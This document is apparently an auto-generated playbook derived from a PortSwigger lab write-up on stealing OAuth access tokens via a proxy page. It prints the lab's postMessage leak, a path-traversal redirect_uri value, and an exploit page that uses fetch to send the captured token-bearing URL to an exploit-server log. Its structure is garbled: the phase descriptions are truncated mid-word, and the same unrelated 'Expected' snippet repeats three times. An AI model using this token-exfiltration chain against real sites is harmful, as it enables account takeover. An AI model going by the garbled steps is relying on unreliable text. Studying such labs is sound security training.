# Stealing OAuth access tokens via a proxy page

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-98E72BDABD29405F`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/OAuth-Authentication/OAuth-6/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/OAuth-Authentication/OAuth-6/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Stealing OAuth access tokens via a proxy page! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Stealing OAuth access tokens via a proxy page! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for Stealing OAuth access tokens via a proxy page and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite

## Phases

### exploitation: Exploitation

Home page: Login as user wiener: When we clicked the "My account" link, it'll redirect us to /social-login, which using a social media account to login. Hence, it's using OAuth authentication. When we redirected to /social-login, it'll also redirect us to /auth, with parameters: client_id: jir8lvdj920kd648mrpo1 redirect_uri: https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback response_type: token nonce: 1939608024 scope: openid profile email The response_type paramet

Documented artifact:

    parent.postMessage({type: 'onload', data: window.location.href}, '*')
    function submitForm(form, ev) {
        ev.preventDefault();
        const formData = new FormData(document.getElementById("comment-form"));
        const hashParams = new URLSearchParams(window.location.hash.substr(1));
        const o = {};
        formData.forEach((v, k) => o[k] = v);
        hashParams.forEach((v, k) => o[k] = v);
        parent.postMessage({type: 'oncomment', content: o}, '*');
        form.reset();
    }

**Expected:** window.addEventListener('message', function(e) {
        if (e.data.type === 'oncomment') {
            e.data.content['csrf'] = 'ikkgAjb1DebDNVlrPrXffMKxZeYsWtSY';
            const body = decodeURIComponent(new URLSearchParams(e.data.content).toString());
            fetch("/post/comment",
                {
                    method: "POST",
                    body: body
                }
            ).then(r => window.location.reload());
        }
    }, false)

[...]

### exploitation: Exploitation (command 2)

Home page: Login as user wiener: When we clicked the "My account" link, it'll redirect us to /social-login, which using a social media account to login. Hence, it's using OAuth authentication. When we redirected to /social-login, it'll also redirect us to /auth, with parameters: client_id: jir8lvdj920kd648mrpo1 redirect_uri: https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback response_type: token nonce: 1939608024 scope: openid profile email The response_type paramet

Documented artifact:
redirect_uri=https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback/../post/comment/comment-form

**Expected:** window.addEventListener('message', function(e) {
        if (e.data.type === 'oncomment') {
            e.data.content['csrf'] = 'ikkgAjb1DebDNVlrPrXffMKxZeYsWtSY';
            const body = decodeURIComponent(new URLSearchParams(e.data.content).toString());
            fetch("/post/comment",
                {
                    method: "POST",
                    body: body
                }
            ).then(r => window.location.reload());
        }
    }, false)

[...]

### exploitation: Exploitation (command 3)

Home page: Login as user wiener: When we clicked the "My account" link, it'll redirect us to /social-login, which using a social media account to login. Hence, it's using OAuth authentication. When we redirected to /social-login, it'll also redirect us to /auth, with parameters: client_id: jir8lvdj920kd648mrpo1 redirect_uri: https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback response_type: token nonce: 1939608024 scope: openid profile email The response_type paramet

Documented artifact:

    
        OAuth-6
    
    
        

        
            // Listen for web messages
            window.addEventListener('message', function(e) {
                // Output to the exploit server access log
                fetch('https://exploit-0a0300ec03083556c09bc2f601e90082.exploit-server.net/log?data=' + encodeURIComponent(e.data.data))
            }, false)

**Expected:** window.addEventListener('message', function(e) {
        if (e.data.type === 'oncomment') {
            e.data.content['csrf'] = 'ikkgAjb1DebDNVlrPrXffMKxZeYsWtSY';
            const body = decodeURIComponent(new URLSearchParams(e.data.content).toString());
            fetch("/post/comment",
                {
                    method: "POST",
                    body: body
                }
            ).then(r => window.location.reload());
        }
    }, false)

[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/OAuth-Authentication/OAuth-6/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/OAuth-Authentication/OAuth-6/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
